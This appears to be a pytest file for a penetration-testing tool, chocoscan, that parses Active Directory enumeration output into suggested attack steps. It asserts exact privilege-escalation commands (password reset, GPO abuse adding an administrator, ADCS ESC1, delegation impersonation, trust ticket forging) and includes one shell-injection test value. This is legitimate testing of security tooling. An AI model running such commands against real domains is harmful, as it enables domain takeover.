"""Chemins d'attaque AD : lecture des sorties d'outils, puis quêtes avec leur commande."""

import json
import os
import time
import zipfile

import pytest
from fastapi.testclient import TestClient

from chocoscan import adpaths
from chocoscan.parsers import get_parser
from chocoscan.server import create_app
from chocoscan.workspace import Cred, State, Workspace

H = {"X-Token": "t"}
SID = "S-1-5-21-1-2-3"

# Format de sortie de « certipy find -stdout » (certipy/lib/formatting.py, pretty_print)
CERTIPY = """\
[*] Finding certificate templates
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : corp-DC01-CA
    DNS Name                            : dc01.corp.local
    Web Enrollment
      HTTP
        Enabled                         : True
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates
  0
    Template Name                       : UserSAN
    Certificate Authorities             : corp-DC01-CA
    Enabled                             : True
    Permissions
      Enrollment Permissions
        Enrollment Rights               : CORP.LOCAL\\Domain Users
                                          CORP.LOCAL\\Domain Admins
    [+] User Enrollable Principals      : CORP.LOCAL\\Domain Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
    [*] Remarks
      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation.
"""

# Format de « bloodyAD get writable --detail »
WRITABLE = """
distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=corp,DC=local
permission: WRITE

distinguishedName: CN=John Smith,CN=Users,DC=corp,DC=local
permission: WRITE

distinguishedName: CN=Helpdesk,CN=Users,DC=corp,DC=local
member: WRITE

distinguishedName: CN=svc_web,CN=Users,DC=corp,DC=local
msDS-KeyCredentialLink: WRITE
servicePrincipalName: WRITE
description: WRITE

distinguishedName: DC=corp.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=corp,DC=local
dnsNode: CREATE_CHILD
"""

# Format de impacket-findDelegation (printTable)
DELEGATION = """\
Impacket v0.13.0

AccountName  AccountType  DelegationType                      DelegationRightsTo   SPN Exists
-----------  -----------  ----------------------------------  -------------------  ----------
svc_sql      Person       Constrained w/ Protocol Transition  cifs/dc01.corp.local  No
WEB01$       Computer     Unconstrained                       N/A                  Yes
"""


def bh_zip(path):
    """john -ForceChangePassword-> mary, membre de Ops -AddMember-> Backup, qui a les droits DCSync."""
    def obj(rid, sam, kind, aces=(), **extra):
        props = {"samaccountname": sam, "name": f"{sam.upper()}@CORP.LOCAL", "enabled": True,
                 "distinguishedname": f"CN={sam},CN=Users,DC=CORP,DC=LOCAL", **extra.pop("props", {})}
        return {"ObjectIdentifier": f"{SID}-{rid}", "Properties": props,
                "Aces": [{"PrincipalSID": p, "RightName": r} for p, r in aces], **extra}

    users = [obj(1001, "john", "u", PrimaryGroupSID=f"{SID}-513"),
             obj(1002, "mary", "u", [(f"{SID}-1001", "ForceChangePassword")], PrimaryGroupSID=f"{SID}-513"),
             obj(1003, "svc_web", "u", props={"hasspn": True}),
             obj(1004, "old", "u", props={"dontreqpreauth": True})]
    groups = [obj(1100, "Ops", "g", Members=[{"ObjectIdentifier": f"{SID}-1002"}]),
              obj(1101, "Backup", "g", [(f"{SID}-1100", "AddMember"), (f"{SID}-512", "GenericAll")]),
              obj(512, "Domain Admins", "g", Members=[]), obj(513, "Domain Users", "g", Members=[])]
    domains = [{"ObjectIdentifier": SID, "Properties": {"name": "CORP.LOCAL"},
                "Aces": [{"PrincipalSID": f"{SID}-1101", "RightName": "GetChanges"},
                         {"PrincipalSID": f"{SID}-1101", "RightName": "GetChangesAll"}]}]
    with zipfile.ZipFile(path, "w") as z:
        for name, data in (("users", users), ("groups", groups), ("domains", domains)):
            z.writestr(f"20261223_{name}.json", json.dumps({"data": data, "meta": {"type": name, "version": 6}}))


def _state(*creds):
    st = State(name="box", target="10.10.11.5", scope=["10.10.11.5"])
    st.domain = "corp.local"
    st.creds = [Cred(id=str(i), user=u, secret=s, kind=k) for i, (u, s, k) in enumerate(creds)]
    return st


def _parse(name, tmp_path, console):
    return get_parser(name)(tmp_path / "job", console, State(name="box", target="10.10.11.5"))


def test_bloodhound_path_to_the_domain_starts_from_the_owned_account(tmp_path):
    bh_zip(tmp_path / "20261223_bloodhound.zip")
    res = _parse("bloodhound", tmp_path, "INFO: Compressing output into 20261223_bloodhound.zip\n")
    adpaths.merge(tmp_path, res.ad)
    data = adpaths.load(tmp_path)

    quests = adpaths.quests(_state(("CORP\\john", "S3cret!", "mot de passe")), data)
    path = quests[0]
    assert path["id"].startswith("ad:path:") and "3 étapes" in path["title"]
    assert "john —ForceChangePassword→ mary" in path["why"] and "Ops —AddMember→ Backup" in path["why"]
    assert "DCSync→" in path["why"]
    assert path["command"] == ("bloodyAD --host 10.10.11.5 -d corp.local -u john -p '<MDP>' "
                               "set password mary 'Choco123!'")
    assert "S3cret!" not in json.dumps(quests)                     # jamais le secret en clair
    ids = [q["id"] for q in quests]
    assert "ad:asrep" in ids and "ad:kerberoast" in ids


def test_a_new_password_brings_its_rights_without_a_new_collection(tmp_path):
    bh_zip(tmp_path / "x.zip")
    adpaths.merge(tmp_path, _parse("bloodhound", tmp_path, "Compressing output into x.zip").ad)
    data = adpaths.load(tmp_path)
    assert not [q for q in adpaths.quests(_state(), data) if q["id"].startswith(("ad:acl", "ad:path"))]

    quests = adpaths.quests(_state(("mary", "aa" * 16, "hash NTLM")), data)
    direct = next(q for q in quests if q["id"].startswith("ad:acl:mary:"))
    assert "via le groupe Ops" in direct["title"]
    assert direct["tool"] == "bloodyad-add-member"
    assert direct["values"] == {"ad_group": "Backup", "ad_member": "mary"}
    assert "-p ':<HASH_NT>'" in direct["command"]

    admin = adpaths.quests(_state(("mary", "x", "mot de passe"), ("john", "y", "mot de passe")), data)
    assert admin[0]["id"].startswith("ad:path:")


def bh_zip_advanced(path):
    """GPO liée à une OU qui contient un poste ; confiance de domaine ; session d'un admin du domaine."""
    gpo, ou, comp, admin = f"{SID}-GPO1", f"{SID}-OU1", f"{SID}-2001", f"{SID}-2002"
    users = [{"ObjectIdentifier": f"{SID}-1001", "Properties": {"samaccountname": "john"}},
              {"ObjectIdentifier": admin, "Properties": {"samaccountname": "admin1"}}]
    groups = [{"ObjectIdentifier": f"{SID}-512", "Properties": {"name": "DOMAIN ADMINS@CORP.LOCAL"},
               "Members": [{"ObjectIdentifier": admin}]}]
    computers = [{"ObjectIdentifier": comp, "Properties": {"name": "WS01.CORP.LOCAL"},
                  "PrivilegedSessions": {"Results": [{"ComputerSID": comp, "UserSID": admin}]}}]
    gpos = [{"ObjectIdentifier": gpo, "Properties": {"name": "PWNME@CORP.LOCAL"},
             "Aces": [{"PrincipalSID": f"{SID}-1001", "RightName": "GenericAll"}]}]
    ous = [{"ObjectIdentifier": ou, "Properties": {"name": "WORKSTATIONS@CORP.LOCAL"},
            "ChildObjects": [{"ObjectIdentifier": comp, "ObjectType": "Computer"}],
            "Links": [{"GUID": gpo, "IsEnforced": False}]}]
    domains = [{"ObjectIdentifier": SID, "Properties": {"name": "CORP.LOCAL"},
                "ChildObjects": [{"ObjectIdentifier": ou, "ObjectType": "OU"}],
                "Trusts": [{"TargetDomainName": "CHILD.CORP.LOCAL", "TargetDomainSid": "S-1-5-21-9-9-9",
                            "TrustDirection": "Bidirectional", "TrustType": "ParentChild",
                            "IsTransitive": True, "SidFilteringEnabled": False}]}]
    with zipfile.ZipFile(path, "w") as z:
        for name, data in (("users", users), ("groups", groups), ("computers", computers),
                          ("gpos", gpos), ("ous", ous), ("domains", domains)):
            z.writestr(f"20261223_{name}.json", json.dumps({"data": data, "meta": {"type": name, "version": 6}}))


def test_a_writable_gpo_points_to_its_computers(tmp_path):
    bh_zip_advanced(tmp_path / "x.zip")
    adpaths.merge(tmp_path, _parse("bloodhound", tmp_path, "Compressing output into x.zip").ad)
    data = adpaths.load(tmp_path)

    quests = adpaths.quests(_state(("john", "S3cret!", "mot de passe")), data)
    gpo = next(q for q in quests if q["id"].startswith("ad:acl:john:GenericAll:"))
    assert "1 machine(s)" in gpo["why"]
    assert "pygpoabuse.py" in gpo["command"] and f"-gpo-id {SID}-GPO1".upper() in gpo["command"].upper()
    assert "net localgroup administrators john /add" in gpo["command"]


def test_domain_trust_and_admin_session_become_quests(tmp_path):
    bh_zip_advanced(tmp_path / "x.zip")
    adpaths.merge(tmp_path, _parse("bloodhound", tmp_path, "Compressing output into x.zip").ad)
    data = adpaths.load(tmp_path)

    quests = adpaths.quests(_state(), data)         # même sans identifiant, c'est du renseignement
    trust = next(q for q in quests if q["id"].startswith("ad:trust:"))
    assert "CHILD.CORP.LOCAL" in trust["title"] and "ParentChild" in trust["title"]
    assert "filtrage SID est désactivé" in trust["why"]
    assert "impacket-ticketer" in trust["command"] and "S-1-5-21-9-9-9-512" in trust["command"]

    session = next(q for q in quests if q["id"].startswith("ad:session:"))
    assert "admin1" in session["title"] and "WS01.CORP.LOCAL" in session["title"]
    assert session["severity"] == "high" and session["tool"] == "secretsdump"


def test_bloodhound_zip_name_cannot_leave_the_jobs_folder(tmp_path):
    jobs = tmp_path / "jobs"
    jobs.mkdir()
    bh_zip(tmp_path / "ailleurs.zip")
    res = get_parser("bloodhound")(jobs / "job", "Compressing output into ../ailleurs.zip", State(name="box", target="h"))
    assert not res.ad


def test_bloodyad_writable_keeps_only_useful_rights(tmp_path):
    res = _parse("writable", tmp_path, WRITABLE)
    entries = {name: rights for _, name, _, rights in res.ad["writable"][""]}
    assert entries == {"John Smith": ["GenericWrite"], "Helpdesk": ["AddMember"],
                       "svc_web": ["AddKeyCredentialLink", "WriteSPN"]}
    adpaths.merge(tmp_path, {"writable": {"john.smith": res.ad["writable"][""]}})
    quests = adpaths.quests(_state(("john.smith", "pw", "mot de passe")), adpaths.load(tmp_path))
    titles = [q["title"] for q in quests]
    assert titles == ["john.smith : AddKeyCredentialLink sur svc_web", "john.smith : AddMember sur Helpdesk"]
    assert "shadow auto" in quests[0]["command"] and "-account svc_web" in quests[0]["command"]


def test_certipy_findings_and_commands(tmp_path):
    res = _parse("certipy", tmp_path, CERTIPY)
    assert [(h["esc"], h["template"], h["ca"]) for h in res.ad["adcs"]] == [
        ("ESC8", "", "corp-DC01-CA"), ("ESC1", "UserSAN", "corp-DC01-CA")]
    assert [f.title for f in res.findings] == ["ESC8 : corp-DC01-CA", "ESC1 : UserSAN"]
    res.ad["adcs"][1]["who"] = "john"
    quests = adpaths.quests(_state(("john", "pw", "mot de passe")), res.ad)
    esc1 = next(q for q in quests if "ESC1" in q["title"])
    assert esc1["command"] == ("certipy-ad req -u john@corp.local -p '<MDP>' -dc-ip 10.10.11.5 -ca corp-DC01-CA "
                               "-template UserSAN -upn administrator@corp.local")
    assert esc1["values"] == {"ca_name": "corp-DC01-CA", "template": "UserSAN"}


def test_delegation_table(tmp_path):
    res = _parse("delegation", tmp_path, DELEGATION)
    assert res.ad["delegation"] == [
        {"account": "svc_sql", "type": "Constrained w/ Protocol Transition", "rights": "cifs/dc01.corp.local"},
        {"account": "WEB01$", "type": "Unconstrained", "rights": ""}]
    quests = adpaths.quests(_state(("svc_sql", "pw", "mot de passe")), res.ad)
    getst = next(q for q in quests if q["id"].startswith("ad:deleg:svc_sql"))
    assert getst["command"] == ("impacket-getST -spn cifs/dc01.corp.local -impersonate Administrator "
                                "-dc-ip 10.10.11.5 'corp.local/svc_sql:<MDP>'")


def test_names_from_the_domain_are_quoted_in_commands(tmp_path):
    adpaths.merge(tmp_path, {"writable": {"john": [["CN=x,DC=c", "a'; id #", "group", ["AddMember"]]]}})
    q = adpaths.quests(_state(("john", "pw", "mot de passe")), adpaths.load(tmp_path))[0]
    assert "add groupMember 'a'\\''; id #' john" in q["command"]


@pytest.mark.skipif(os.name == "nt", reason="faux binaires sh : POSIX seulement")
def test_a_certipy_job_becomes_a_quest(tmp_path, monkeypatch):
    fake = tmp_path / "certipy-ad"
    fake.write_text("#!/bin/sh\ncat <<'FIN'\n" + CERTIPY + "FIN\n")
    fake.chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path}{os.pathsep}{os.environ['PATH']}")
    ws = Workspace("box")
    ws.create("10.10.11.5", "corp.local", ["10.10.11.5", "corp.local"])
    with TestClient(create_app("t")) as client:
        r = client.post("/api/workspaces/box/jobs", headers=H,
                        json={"tool": "certipy-find", "values": {"user": "john", "password": "pw"}})
        assert r.status_code == 200, r.text
        for _ in range(100):
            job = client.get("/api/workspaces/box/jobs", headers=H).json()[0]
            if job["status"] != "running" and job["parsed"]:
                break
            time.sleep(0.1)
        assert job["parsed"] == "2 résultat(s) : voir les quêtes"
        quests = client.get("/api/workspaces/box/quests", headers=H).json()["quests"]
    titles = [q["title"] for q in quests if q["cat"] == "ad"]
    assert titles == ["AD CS ESC8 : corp-DC01-CA", "AD CS ESC1 : UserSAN"]
    assert "-u john@corp.local" in next(q for q in quests if "ESC1" in q["title"])["command"]
